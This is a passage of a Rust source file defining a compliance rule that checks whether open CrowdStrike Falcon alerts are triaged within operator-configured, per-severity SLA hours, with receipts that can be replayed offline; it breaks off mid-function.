//! CrowdStrike Falcon alerts timely triage rule (`IAN-506`, `ISM-1228`).
//!
//! Pure evaluation of open CrowdStrike Falcon Alerts v2 records against operator-configured
//! minimum severity and per-severity triage SLA hours.
//!
//! Every run persists a full [`RuleReceipt`] carrying only allowlisted alert metadata (never raw
//! command lines, client secrets, or bearer tokens), and every recorded check carries compact
//! `O(1)` [`JudgedInputs`] and recorded settings so both [`RuleReceipt::replay`] and portable
//! connector-check replay (`portable::verify_judged`) reproduce the exact outcome offline.

use std::{cmp::Reverse, collections::BTreeMap};

use chrono::{DateTime, Duration as ChronoDuration, Utc};
use serde::{Deserialize, Serialize};

use super::rules::{
    ALERTS_SCOPE, Alert, COLLECTOR_VERSION, Inputs, MAX_CLOCK_SKEW, Outcome, SOURCE, SourceError,
    coverage_reason, rebuilt_coverage, source_error_detail,
};
use crate::{
    connector_contract::{
        CheckResult, Collection, CollectionRun, Coverage, CoverageReason, CoverageState,
        Observation, Outcome as ContractOutcome, Provider, RuleIdentity, Target,
        catalog::{CatalogRule, RuleVersion},
        portable::{self, Judge, Judged},
    },
    test_settings::{
        self, Bounds, Control, Kind, Parameter, ParameterInput, RuleParameterInput, RuleParameters,
        Settings,
    },
};

pub const RULE_ID: &str = "crowdstrike-falcon-alerts-triaged";
pub const RULE_VERSION: &str = "crowdstrike-falcon-alerts-triaged@1";
pub const SCOPES: [&str; 1] = [ALERTS_SCOPE];

pub const SEVERITY_OPTIONS: &[&str] = &["informational", "low", "medium", "high", "critical"];

const ALERTS_ENDPOINT_DESCRIPTION: &str =
    "GET /alerts/queries/alerts/v2 and POST /alerts/entities/alerts/v2";

/// Canonical CrowdStrike Falcon alert severity tiers ordered from lowest to highest.
///
/// CrowdStrike Alerts v2 maps numeric severity `0..=100` to five tiers:
/// `0..=19` Informational, `20..=39` Low, `40..=59` Medium, `60..=79` High, `80..=100` Critical.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Severity {
    Informational = 0,
    Low = 1,
    Medium = 2,
    High = 3,
    Critical = 4,
}

impl Severity {
    const ALL_DESCENDING: [Self; 5] = [
        Self::Critical,
        Self::High,
        Self::Medium,
        Self::Low,
        Self::Informational,
    ];

    pub const fn as_str(self) -> &'static str {
        match self {
            Self::Informational => "informational",
            Self::Low => "low",
            Self::Medium => "medium",
            Self::High => "high",
            Self::Critical => "critical",
        }
    }

    pub fn parse_operator_name(raw: &str) -> Option<Self> {
        match raw.trim().to_ascii_lowercase().as_str() {
            "informational" => Some(Self::Informational),
            "low" => Some(Self::Low),
            "medium" => Some(Self::Medium),
            "high" => Some(Self::High),
            "critical" => Some(Self::Critical),
            _ => None,
        }
    }

    fn parse_wire_name(raw: &str) -> Option<Self> {
        match raw.trim().to_ascii_lowercase().as_str() {
            "informational" | "info" => Some(Self::Informational),
            "low" => Some(Self::Low),
            "medium" => Some(Self::Medium),
            "high" => Some(Self::High),
            "critical" => Some(Self::Critical),
            _ => None,
        }
    }

    const fn from_numeric(value: u32) -> Option<Self> {
        match value {
            0..=19 => Some(Self::Informational),
            20..=39 => Some(Self::Low),
            40..=59 => Some(Self::Medium),
            60..=79 => Some(Self::High),
            80..=100 => Some(Self::Critical),
            _ => None,
        }
    }

    /// Resolves severity from CrowdStrike's numeric `severity` and string `severity_name`.
    /// When both are present, they must parse cleanly and agree; otherwise fails closed (`None`).
    fn resolve(numeric: Option<u32>, name: Option<&str>) -> Option<Self> {
        let trimmed_name = name.map(str::trim).filter(|value| !value.is_empty());
        match (numeric, trimmed_name) {
            (Some(value), Some(label)) => {
                let by_num = Self::from_numeric(value)?;
                let by_name = Self::parse_wire_name(label)?;
                (by_num == by_name).then_some(by_num)
            }
            (Some(value), None) => Self::from_numeric(value),
            (None, Some(label)) => Self::parse_wire_name(label),
            (None, None) => None,
        }
    }

    const fn sla_parameter(self) -> &'static Parameter {
        match self {
            Self::Critical => &CRITICAL_TRIAGE_SLA_HOURS,
            Self::High => &HIGH_TRIAGE_SLA_HOURS,
            Self::Medium => &MEDIUM_TRIAGE_SLA_HOURS,
            Self::Low => &LOW_TRIAGE_SLA_HOURS,
            Self::Informational => &INFORMATIONAL_TRIAGE_SLA_HOURS,
        }
    }
}

/// Non-closed CrowdStrike Falcon Alerts v2 lifecycle statuses evaluated against triage SLAs.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum OpenStatus {
    New,
    InProgress,
    Reopened,
}

impl OpenStatus {
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::New => "new",
            Self::InProgress => "in_progress",
            Self::Reopened => "reopened",
        }
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum AlertStatus {
    Open(OpenStatus),
    Closed,
}

impl AlertStatus {
    fn parse(raw: Option<&str>) -> Option<Self> {
        match raw?.trim().to_ascii_lowercase().as_str() {
            "new" => Some(Self::Open(OpenStatus::New)),
            "in_progress" => Some(Self::Open(OpenStatus::InProgress)),
            "reopened" => Some(Self::Open(OpenStatus::Reopened)),
            "closed" => Some(Self::Closed),
            _ => None,
        }
    }
}

pub fn valid_severity(value: &str) -> bool {
    Severity::parse_operator_name(value).is_some()
}

pub const MINIMUM_SEVERITY: Parameter = Parameter {
    key: "minimum_severity",
    label: "Minimum alert severity",
    description: "Lowest CrowdStrike Falcon alert severity in scope for triage SLA evaluation.",
    kind: Kind::Label,
    default: None,
    valid_name: valid_severity,
    name_hint: "informational, low, medium, high, or critical",
    ignore_case: true,
};

pub const CRITICAL_TRIAGE_SLA_HOURS: Parameter = Parameter {
    key: "critical_triage_sla_hours",
    label: "Critical alert triage SLA (hours)",
    description: "Maximum age in whole hours an open critical Falcon alert may remain untriaged.",
    kind: Kind::Label,
    default: None,
    valid_name: test_settings::valid_positive_hours,
    name_hint: "positive whole hours",
    ignore_case: false,
};

pub const HIGH_TRIAGE_SLA_HOURS: Parameter = Parameter {
    key: "high_triage_sla_hours",
    label: "High alert triage SLA (hours)",
    description: "Maximum age in whole hours an open high-severity Falcon alert may remain untriaged.",
    kind: Kind::Label,
    default: None,
    valid_name: test_settings::valid_positive_hours,
    name_hint: "positive whole hours",
    ignore_case: false,
};

pub const MEDIUM_TRIAGE_SLA_HOURS: Parameter = Parameter {
    key: "medium_triage_sla_hours",
    label: "Medium alert triage SLA (hours)",
    description: "Maximum age in whole hours an open medium-severity Falcon alert may remain untriaged.",
    kind: Kind::Label,
    default: None,
    valid_name: test_settings::valid_positive_hours,
    name_hint: "positive whole hours",
    ignore_case: false,
};

pub const LOW_TRIAGE_SLA_HOURS: Parameter = Parameter {
    key: "low_triage_sla_hours",
    label: "Low alert triage SLA (hours)",
    description: "Maximum age in whole hours an open low-severity Falcon alert may remain untriaged.",
    kind: Kind::Label,
    default: None,
    valid_name: test_settings::valid_positive_hours,
    name_hint: "positive whole hours",
    ignore_case: false,
};

pub const INFORMATIONAL_TRIAGE_SLA_HOURS: Parameter = Parameter {
    key: "informational_triage_sla_hours",
    label: "Informational alert triage SLA (hours)",
    description: "Maximum age in whole hours an open informational Falcon alert may remain untriaged.",
    kind: Kind::Label,
    default: None,
    valid_name: test_settings::valid_positive_hours,
    name_hint: "positive whole hours",
    ignore_case: false,
};

pub const PARAMETERS: RuleParameters = RuleParameters {
    rule_id: RULE.id,
    parameters: &[
        MINIMUM_SEVERITY,
        CRITICAL_TRIAGE_SLA_HOURS,
        HIGH_TRIAGE_SLA_HOURS,
        MEDIUM_TRIAGE_SLA_HOURS,
        LOW_TRIAGE_SLA_HOURS,
        INFORMATIONAL_TRIAGE_SLA_HOURS,
    ],
};

pub const PARAMETER_INPUTS: &[RuleParameterInput] = &[
    RuleParameterInput {
        rule_id: RULE.id,
        key: MINIMUM_SEVERITY.key,
        input: ParameterInput {
            control: Control::Choice,
            bounds: None,
            options: SEVERITY_OPTIONS,
        },
    },
    RuleParameterInput {
        rule_id: RULE.id,
        key: CRITICAL_TRIAGE_SLA_HOURS.key,
        input: ParameterInput {
            control: Control::Hours,
            bounds: Some(Bounds { min: 1, max: None }),
            options: &[],
        },
    },
    RuleParameterInput {
        rule_id: RULE.id,
        key: HIGH_TRIAGE_SLA_HOURS.key,
        input: ParameterInput {
            control: Control::Hours,
            bounds: Some(Bounds { min: 1, max: None }),
            options: &[],
        },
    },
    RuleParameterInput {
        rule_id: RULE.id,
        key: MEDIUM_TRIAGE_SLA_HOURS.key,
        input: ParameterInput {
            control: Control::Hours,
            bounds: Some(Bounds { min: 1, max: None }),
            options: &[],
        },
    },
    RuleParameterInput {
        rule_id: RULE.id,
        key: LOW_TRIAGE_SLA_HOURS.key,
        input: ParameterInput {
            control: Control::Hours,
            bounds: Some(Bounds { min: 1, max: None }),
            options: &[],
        },
    },
    RuleParameterInput {
        rule_id: RULE.id,
        key: INFORMATIONAL_TRIAGE_SLA_HOURS.key,
        input: ParameterInput {
            control: Control::Hours,
            bounds: Some(Bounds { min: 1, max: None }),
            options: &[],
        },
    },
];

pub const RULE: RuleIdentity = RuleIdentity {
    id: RULE_ID,
    version: RULE_VERSION,
    provider: Provider::CrowdstrikeFalcon,
    permissions: &SCOPES,
    check_prefix: RULE_ID,
    record_addressed: true,
    title: "CrowdStrike Falcon alerts are triaged within the operator's SLA",
    statement: "Every open CrowdStrike Falcon alert at or above the operator's minimum severity must be triaged within the operator's configured SLA hours.",
};

pub const CATALOG: CatalogRule = CatalogRule {
    rule: RULE,
    resource_scope: "Open CrowdStrike Falcon alerts from GET /alerts/queries/alerts/v2?filter=status:!'closed' hydrated via POST /alerts/entities/alerts/v2.",
    how_to_fix: "Triage and close overdue CrowdStrike Falcon alerts within SLA, grant the API client the Alerts: READ scope, configure minimum severity and per-severity triage SLA hours on this test's Settings page, and run the check again.",
    versions: &[RuleVersion {
        version: RULE_VERSION,
        checks: "Lists non-closed Falcon alerts via Alerts v2 (GET /alerts/queries/alerts/v2 and POST /alerts/entities/alerts/v2) and evaluates every new, in_progress, or reopened alert at or above minimum severity against the operator's per-severity triage SLA hours from created_timestamp. Records alert metadata without raw command lines; provides partial automated evidence for ISM-1228.",
        passes_when: "Alerts were read in full, operator minimum severity and per-severity triage SLA thresholds for every in-scope tier are set, every alert carries a valid status and severity, every in-scope open alert carries a valid created_timestamp, and zero non-closed in-scope alerts exceed their configured SLA.",
        fails_when: "Alerts were read in full, operator thresholds are set, and at least one non-closed (new, in_progress, or reopened) alert at or above minimum severity exceeds its configured triage SLA.",
        insufficient_when: "Alerts: READ is missing, token authentication failed, HTTP 429 exceeded retries, pagination or entity hydration truncated before meta.pagination.total, an alert has an unrecognized status/severity or an in-scope open alert has a missing/future created_timestamp, or minimum severity or any required per-severity SLA setting is unset.",
    }],
};

pub const JUDGE: Judge = Judge {
    rule_id: RULE.id,
    rule_version: RULE.version,
    judge: judge_alerts,
};

fn parameter_by_key(key: &str) -> Option<&'static Parameter> {
    PARAMETERS
        .parameters
        .iter()
        .find(|parameter| parameter.key == key)
}

/// Resolved operator parameters for [`PARAMETERS`]. All parameters start unset (`None`) because
/// `ISM-1228` states no universal numeric SLA.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct Parameters {
    pub minimum_severity: Option<String>,
    pub critical_triage_sla_hours: Option<u32>,
    pub high_triage_sla_hours: Option<u32>,
    pub medium_triage_sla_hours: Option<u32>,
    pub low_triage_sla_hours: Option<u32>,
    pub informational_triage_sla_hours: Option<u32>,
}

impl Parameters {
    /// Normalizes operator settings identically on store and replay.
    pub fn from_settings(settings: &Settings) -> Self {
        let minimum_severity = settings
            .label(MINIMUM_SEVERITY.key)
            .and_then(|label| Severity::parse_operator_name(&label))
            .map(|severity| severity.as_str().to_owned());
        Self {
            minimum_severity,
            critical_triage_sla_hours: test_settings::parse_hours_setting(
                settings,
                CRITICAL_TRIAGE_SLA_HOURS.key,
            ),
            high_triage_sla_hours: test_settings::parse_hours_setting(
                settings,
                HIGH_TRIAGE_SLA_HOURS.key,
            ),
            medium_triage_sla_hours: test_settings::parse_hours_setting(
                settings,
                MEDIUM_TRIAGE_SLA_HOURS.key,
            ),
            low_triage_sla_hours: test_settings::parse_hours_setting(
                settings,
                LOW_TRIAGE_SLA_HOURS.key,
            ),
            informational_triage_sla_hours: test_settings::parse_hours_setting(
                settings,
                INFORMATIONAL_TRIAGE_SLA_HOURS.key,
            ),
        }
    }

    pub fn min_severity(&self) -> Option<Severity> {
        self.minimum_severity
            .as_deref()
            .and_then(Severity::parse_operator_name)
    }

    pub fn sla_hours(&self, severity: Severity) -> Option<u32> {
        let hours = match severity {
            Severity::Critical => self.critical_triage_sla_hours,
            Severity::High => self.high_triage_sla_hours,
            Severity::Medium => self.medium_triage_sla_hours,
            Severity::Low => self.low_triage_sla_hours,
            Severity::Informational => self.informational_triage_sla_hours,
        };
        hours.filter(|&value| value >= 1)
    }

    /// Parameter keys that must be configured before this rule can decide.
    pub fn missing_parameter_keys(&self) -> Vec<&'static str> {
        let mut missing = Vec::new();
        match self.min_severity() {
            None => {
                missing.push(MINIMUM_SEVERITY.key);
                if self.sla_hours(Severity::Critical).is_none() {
                    missing.push(CRITICAL_TRIAGE_SLA_HOURS.key);
                }
            }
            Some(min_severity) => {
                for severity in Severity::ALL_DESCENDING {
                    if severity >= min_severity && self.sla_hours(severity).is_none() {
                        missing.push(severity.sla_parameter().key);
                    }
                }
            }
        }
        missing
    }
}

/// Evidence recorded for one overdue open Falcon alert. Strictly allowlisted: carries no raw
/// command lines, client secrets, or bearer tokens.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct OverdueAlert {
    pub composite_id: String,
    pub severity: Severity,
    pub severity_value: Option<u32>,
    pub status: OpenStatus,
    pub product: Option<String>,
    pub tactic: Option<String>,
    pub technique: Option<String>,
    pub device_id: Option<String>,
    pub hostname: Option<String>,
    pub created_timestamp: DateTime<Utc>,
    pub updated_timestamp: Option<DateTime<Utc>>,
    pub age_hours: u64,
    pub age_seconds: u64,
    #[serde(default)]
    pub age_subsec_nanos: u32,
    pub sla_hours: u32,
    pub read_at: DateTime<Utc>,
}

/// Full triage assessment stored in the run receipt.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct Assessment {
    pub outcome: Outcome,
    pub coverage: CoverageState,
    pub coverage_reasons: Vec<CoverageReason>,
    pub missing_parameters: Vec<String>,
    pub total_alerts: u32,
    pub open_alerts: u32,
    pub in_scope_open_alerts: u32,
    pub overdue_count: u32,
    pub closed_alerts: u32,
    pub unclassified_alerts: u32,
    pub corrupt_timestamp_alerts: u32,
    pub overdue_alerts: Vec<OverdueAlert>,
}

/// Compact per-severity summary attached to [`JudgedInputs`] for deterministic offline replay.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct SeverityAlertSummary {
    pub severity: Severity,
    pub open_count: u32,
    #[serde(default)]
    pub corrupt_timestamp_count: u32,
    pub oldest_open_created_at: Option<DateTime<Utc>>,
    pub newest_open_created_at: Option<DateTime<Utc>>,
}

/// Compact `O(1)` judged summary attached to [`CheckResult`] so portable exports always fit within
/// `portable::MAX_BYTES` (64 KiB) for any alert volume while replaying deterministically offline.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct JudgedInputs {
    pub judged: bool,
    pub total_alerts: u32,
    pub closed_alerts: u32,
    pub unclassified_alerts: u32,
    pub corrupt_timestamp_alerts: u32,
    pub open_by_severity: Vec<SeverityAlertSummary>,
}

/// Exact overflow-safe check whether `(observed_at - created_at) > sla_hours`.
/// Returns `None` if `sla_hours == 0`, `created_at > observed_at + MAX_CLOCK_SKEW`, or arithmetic
/// overflows. Returns `Some(false)` for timestamps within `(observed_at, observed_at + MAX_CLOCK_SKEW]`.
fn age_exceeds_sla(
    created_at: DateTime<Utc>,
    observed_at: DateTime<Utc>,
    sla_hours: u32,
) -> Option<bool> {
    if sla_hours == 0 {
        return None;
    }
    if created_at.signed_duration_since(observed_at) > MAX_CLOCK_SKEW {
        return None;
    }
    let delta = observed_at.signed_duration_since(created_at);
    if delta <= ChronoDuration::zero() {
        return Some(false);
    }
    let secs = u128::try_from(delta.num_seconds()).ok()?;
    let subsec_nanos = delta.subsec_nanos();
    let limit_secs = u128::from(sla_hours).checked_mul(3_600)?;
    Some(secs > limit_secs || (secs == limit_secs && subsec_nanos > 0))
}

fn elapsed_age(created_at: DateTime<Utc>, observed_at: DateTime<Utc>) -> Option<(u64, u64, u32)> {
    let delta = observed_at.signed_duration_since(created_at);
    if delta < ChronoDuration::zero() {
        return None;
    }
    let secs = u64::try_from(delta.num_seconds()).ok()?;
    let subsec_nanos = u32::try_from(delta.subsec_nanos()).ok()?;
    Some((secs, secs / 3_600, subsec_nanos))
}

fn format_age(age_seconds: u64, age_subsec_nanos: u32, sla_hours: u32) -> (String, String) {
    let hours = age_seconds / 3_600;
    let minutes = (age_seconds % 3_600) / 60;
    let seconds = age_seconds % 60;
    let hour_unit = if hours == 1 { "hour" } else { "hours" };
    let sla_secs = u128::from(sla_hours) * 3_600;
    let subsec_past_sla = u128::from(age_seconds) == sla_secs && age_subsec_nanos > 0;
    let age_text = if subsec_past_sla {
        let millis = age_subsec_nanos / 1_000_000;
        if millis > 0 {
            format!("{hours} {hour_unit} 0 minutes 0.{millis:03} seconds")
        } else {
            format!(">{hours} {hour_unit}")
        }
    } else if minutes == 0 && seconds == 0 {
        format!("{hours} {hour_unit}")
    } else if seconds == 0 {
        let min_unit = if minutes == 1 { "minute" } else { "minutes" };
        format!("{hours} {hour_unit} {minutes} {min_unit}")
    } else {
        let min_unit = if minutes == 1 { "minute" } else { "minutes" };
        let sec_unit = if seconds == 1 { "second" } else { "seconds" };
        format!("{hours} {hour_unit} {minutes} {min_unit} {seconds} {sec_unit}")
    };
    let hours_summary = if subsec_past_sla
        || (u128::from(hours) == u128::from(sla_hours)
            && (minutes > 0 || seconds > 0 || age_subsec_nanos > 0))
    {
        format!(">{hours}h")
    } else {
        format!("{hours}h")
    };
    (age_text, hours_summary)
}

impl JudgedInputs {
    /// Checks structural consistency, clock-skew bounds, and overflow safety using checked
    /// arithmetic.
    pub fn consistent(&self, finished_at: DateTime<Utc>) -> bool {
        if !self.judged {
            return self.total_alerts == 0
                && self.closed_alerts == 0
                && self.unclassified_alerts == 0
                && self.corrupt_timestamp_alerts == 0
                && self.open_by_severity.is_empty();
        }
        if self.open_by_severity.len() > 5 {
            return false;
        }
        let entries_valid = self.open_by_severity.iter().all(|entry| {
            if entry.open_count == 0 && entry.corrupt_timestamp_count == 0 {
                return false;
            }
            match (entry.oldest_open_created_at, entry.newest_open_created_at) {
                (Some(oldest), Some(newest)) => {
                    entry.open_count > 0
                        && oldest <= newest
                        && (entry.open_count > 1 || oldest == newest)
                        && newest.signed_duration_since(finished_at) <= MAX_CLOCK_SKEW
                }
                (None, None) => entry.open_count == 0,
                _ => false,
            }
        });
        let strictly_sorted = self
            .open_by_severity
            .windows(2)
            .all(|pair| pair[0].severity < pair[1].severity);
        if !entries_valid || !strictly_sorted {
            return false;
        }
        let mut corrupt_sum = Some(0u32);
        let mut open_sum = Some(0u32);
        for entry in &self.open_by_severity {
            corrupt_sum =
                corrupt_sum.and_then(|acc| acc.checked_add(entry.corrupt_timestamp_count));
            open_sum = open_sum.and_then(|acc| acc.checked_add(entry.open_count));
        }
        if corrupt_sum != Some(self.corrupt_timestamp_alerts) {
            return false;
        }
        let total_sum = open_sum.and_then(|open| {
            self.closed_alerts
                .checked_add(self.unclassified_alerts)
                .and_then(|acc| acc.checked_add(self.corrupt_timestamp_alerts))
                .and_then(|acc| acc.checked_add(open))
        });
        total_sum == Some(self.total_alerts)
    }

    /// Recomputes the contract outcome from compact judged inputs and normalized parameters.
    pub fn outcome(
        &self,
        parameters: &Parameters,
        observed_at: DateTime<Utc>,
    ) -> Option<ContractOutcome> {
        if !self.consistent(observed_at) {
            return None;
        }
        if !self.judged {
            return Some(ContractOutcome::InsufficientEvidence);
        }
        if !parameters.missing_parameter_keys().is_empty() {
            return Some(ContractOutcome::InsufficientEvidence);
        }
        let min_severity = parameters.min_severity()?;
        let mut any_overdue = false;
        let mut in_scope_corrupt = false;
        for summary in &self.open_by_severity {
            if summary.severity >= min_severity {
                if let Some(oldest) = summary.oldest_open_created_at {
                    let sla_hours = parameters.sla_hours(summary.severity)?;
                    if age_exceeds_sla(oldest, observed_at, sla_hours)? {
                        any_overdue = true;
                    }
                }
                if summary.corrupt_timestamp_count > 0 {
                    in_scope_corrupt = true;
                }
            }
        }
        if any_overdue {
            Some(ContractOutcome::Failed)
        } else if self.unclassified_alerts > 0 || in_scope_corrupt {
            Some(ContractOutcome::InsufficientEvidence)
        } else {
            Some(ContractOutcome::Passed)
        }
    }
}

/// Stored record of one Alerts v2 triage evaluation inside the connector's run receipt.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct RuleReceipt {
    pub rule_version: String,
    pub parameters: Parameters,
    pub assessment: Assessment,
}

impl RuleReceipt {
    pub fn new(inputs: &Inputs, settings: &Settings) -> Self {
        let parameters = Parameters::from_settings(settings);
        let assessment = assess_parameters(inputs, &parameters);
        Self {
            rule_version: RULE_VERSION.to_owned(),
            parameters,
            assessment,
        }
    }

    /// Recomputes the assessment offline from stored `inputs` under `settings`.
    pub fn replay(&self, inputs: &Inputs, settings: &Settings) -> Assessment {
        assess(inputs, settings)
    }

    /// Replays using the parameters recorded on the receipt, returning `None` if `rule_version`
    /// is not recognized by this release.
    pub fn replay_recorded(&self, inputs: &Inputs) -> Option<Outcome> {
        (self.rule_version == RULE_VERSION)
            .then(|| assess_parameters(inputs, &self.parameters).outcome)
    }
}

fn evaluate(inputs: &Inputs, parameters: &Parameters) -> (Assessment, JudgedInputs) {
    let missing_keys = parameters.missing_parameter_keys();
    let missing_parameters: Vec<String> =
        missing_keys.iter().map(|key| (*key).to_owned()).collect();

    if let Some(error) = inputs.alerts_error {
        let coverage = Coverage::interrupted(!inputs.alerts.is_empty(), coverage_reason(error));
        return (
            Assessment {
                outcome: Outcome::InsufficientEvidence,
                coverage: coverage.state(),
                coverage_reasons: coverage.reasons().to_vec(),
                missing_parameters,
                total_alerts: 0,
                open_alerts: 0,
                in_scope_open_alerts: 0,
                overdue_count: 0,
                closed_alerts: 0,
                unclassified_alerts: 0,
                corrupt_timestamp_alerts: 0,
                overdue_alerts: Vec::new(),
            },
            JudgedInputs::default(),
        );
    }

    let mut deduped: BTreeMap<&str, &Alert> = BTreeMap::new();
    let mut unclassified_alerts: u32 = 0;
    let mut overflow = false;

    for alert in &inputs.alerts {
        let id = alert.composite_id.trim();
        if id.is_empty() {
            match unclassified_alerts.checked_add(1) {
                Some(next) => unclassified_alerts = next,
                None => overflow = true,
            }
        } else {
            deduped.insert(id, alert);
        }
    }

    let min_severity = parameters.min_severity();
    let settings_ready = missing_keys.is_empty();

    let mut closed_alerts: u32 = 0;
    let mut corrupt_timestamp_alerts: u32 = 0;
    let mut open_alerts: u32 = 0;
    let mut in_scope_open_alerts: u32 = 0;
    let mut open_map: BTreeMap<Severity, SeverityAlertSummary> = BTreeMap::new();
    let mut overdue_alerts: Vec<OverdueAlert> = Vec::new();

    for (composite_id, alert) in deduped {
        match AlertStatus::parse(alert.status.as_deref()) {
            None => match unclassified_alerts.checked_add(1) {
                Some(next) => unclassified_alerts = next,
                None => overflow = true,
            },
            Some(AlertStatus::Closed) => match closed_alerts.checked_add(1) {
                Some(next) => closed_alerts = next,
                None => overflow = true,
            },
            Some(AlertStatus::Open(open_status)) => {
                let Some(severity) =
                    Severity::resolve(alert.severity, alert.severity_name.as_deref())
                else {
                    match unclassified_alerts.checked_add(1) {
                        Some(next) => unclassified_alerts = next,
                        None => overflow = true,
                    }
                    continue;
                };
                let Some(created_at) = alert
                    .created_timestamp
                    .filter(|ts| ts.signed_duration_since(inputs.observed_at) <= MAX_CLOCK_SKEW)
                else {
                    match corrupt_timestamp_alerts.checked_add(1) {
                        Some(next) => corrupt_timestamp_alerts = next,
                        None => overflow = true,
                    }
                    let summary = open_map.entry(severity).or_insert(SeverityAlertSummary {
                        severity,
                        open_count: 0,
                        corrupt_timestamp_count: 0,
                        oldest_open_created_at: None,
                        newest_open_created_at: None,
                    });
                    match summary.corrupt_timestamp_count.checked_add(1) {
                        Some(next) => summary.corrupt_timestamp_count = next,
                        None => overflow = true,
                    }
                    continue;
                };

                match open_alerts.checked_add(1) {
                    Some(next) => open_alerts = next,
                    None => overflow = true,
                }
                open_map
                    .entry(severity)
                    .and_modify(|summary| {
                        match summary.open_count.checked_add(1) {
                            Some(next) => summary.open_count = next,
                            None => overflow = true,
                        }
                        summary.oldest_open_created_at = Some(
                            summary
                                .oldest_open_created_at
                                .map_or(created_at, |oldest| oldest.min(created_at)),
                        );
                        summary.newest_open_created_at = Some(
                            summary
                                .newest_open_created_at
                                .map_or(created_at, |newest| newest.max(created_at)),
                        );
                    })
                    .or_insert(SeverityAlertSummary {
                        severity,
                        open_count: 1,
                        corrupt_timestamp_count: 0,
                        oldest_open_created_at: Some(created_at),
                        newest_open_created_at: Some(created_at),
                    });

                if min_severity.is_some_and(|min| severity >= min) {
                    match in_scope_open_alerts.checked_add(1) {
                        Some(next) => in_scope_open_alerts = next,
                        None => overflow = true,
                    }
                    if settings_ready
                        && let Some(sla_hours) = parameters.sla_hours(severity)
                        && age_exceeds_sla(created_at, inputs.observed_at, sla_hours) == Some(true)
                        && let Some((age_seconds, age_hours, age_subsec_nanos)) =
                            elapsed_age(created_at, inputs.observed_at)
                    {
                        overdue_alerts.push(OverdueAlert {
                            composite_id: composite_id.to_owned(),
                            severity,
                            severity_value: alert.severity,
                            status: open_status,
                            product: alert.product.clone(),
                            tactic: alert.tactic.clone(),
                            technique: alert.technique.clone(),
                            device_id: alert.device_id.clone(),
                            hostname: alert.hostname.clone(),
                            created_timestamp: created_at,
                            updated_timestamp: alert.updated_timestamp,
                            age_hours,
                            age_seconds,
                            age_subsec_nanos,
                            sla_hours,
                            read_at: inputs.observed_at,
                        });
                    }
                }
            }
        }
    }

    overdue_alerts.sort_by(|a, b| {
        (Reverse(a.severity), a.created_timestamp, &a.composite_id).cmp(&(
            Reverse(b.severity),
            b.created_timestamp,
            &b.composite_id,
        ))
    });

    let open_by_severity: Vec<SeverityAlertSummary> = open_map.into_values().collect();
    let total_alerts = closed_alerts
        .checked_add(unclassified_alerts)
        .and_then(|acc| acc.checked_add(corrupt_timestamp_alerts))
        .and_then(|acc| acc.checked_add(open_alerts));

    let (judged, total_alerts) = match total_alerts {
        Some(total) if !overflow => (
            JudgedInputs {
                judged: true,
                total_alerts: total,
                closed_alerts,
                unclassified_alerts,
                corrupt_timestamp_alerts,
                open_by_severity,
            },
            total,
        ),
        _ => (JudgedInputs::default(), 0),
    };

    let outcome = Outcome::from_contract(
        judged
            .outcome(parameters, inputs.observed_at)
            .unwrap_or(ContractOutcome::InsufficientEvidence),
    );
    let mut coverage = Coverage::complete();
    if outcome == Outcome::InsufficientEvidence && !missing_parameters.is_empty() {
        coverage = coverage.and(true, CoverageReason::SettingNotSet);
    }
    let overdue_count = u32::try_from(overdue_alerts.len()).unwrap_or(u32::MAX);

    (
        Assessment {
            outcome,
            coverage: coverage.state(),
            coverage_reasons: coverage.reasons().to_vec(),
            missing_parameters,
            total_alerts,
            open_alerts,
            in_scope_open_alerts,
            overdue_count,
            closed_alerts,
            unclassified_alerts,
            corrupt_timestamp_alerts,
            overdue_alerts,
        },
        judged,
    )
}

pub fn assess(inputs: &Inputs, settings: &Settings) -> Assessment {
    assess_parameters(inputs, &Parameters::from_settings(settings))
}

pub fn assess_parameters(inputs: &Inputs, parameters: &Parameters) -> Assessment {
    evaluate(inputs, parameters).0
}

fn judge_alerts(judged: &Judged<'_>) -> Option<ContractOutcome> {
    if !judged.settings.conforms(PARAMETERS.parameters) {
        return None;
    }
    let inputs = serde_json::from_value::<JudgedInputs>(judged.judged.clone())
        .ok()
        .filter(|inputs| inputs.consistent(judged.finished_at))?;
    inputs.outcome(
        &Parameters::from_settings(&judged.settings),
        judged.finished_at,
    )
}

fn blocking_setting_keys(missing_parameters: &[String]) -> Vec<&'static str> {
    missing_parameters
        .iter()
        .filter_map(|key| parameter_by_key(key).map(|parameter| parameter.key))
        .collect()
}

fn overdue_alert_observation(alert: &OverdueAlert) -> Observation {
    let severity_text = match alert.severity_value {
        Some(value) => format!("{} ({value})", alert.severity.as_str()),
        None => alert.severity.as_str().to_owned(),
    };
    let updated_text = alert
        .updated_timestamp
        .map_or_else(|| "none".to_owned(), |ts| ts.to_rfc3339());
    let (age_text, hours_summary) =
        format_age(alert.age_seconds, alert.age_subsec_nanos, alert.sla_hours);
    Observation {
        key: format!("alert-{}", alert.composite_id),
        label: format!(
            "Overdue {} alert {}",
            alert.severity.as_str(),
            alert.composite_id
        ),
        detail: format!(
            "Composite ID {}; severity {severity_text}; status {}; product {}; tactic {}; technique {}; host ID {}; hostname {}; created {}; updated {updated_text}; age {age_text} ({hours_summary}, SLA {}h); read at {}.",
            alert.composite_id,
            alert.status.as_str(),
            alert.product.as_deref().unwrap_or("unknown"),
            alert.tactic.as_deref().unwrap_or("none"),
            alert.technique.as_deref().unwrap_or("none"),
            alert.device_id.as_deref().unwrap_or("unknown"),
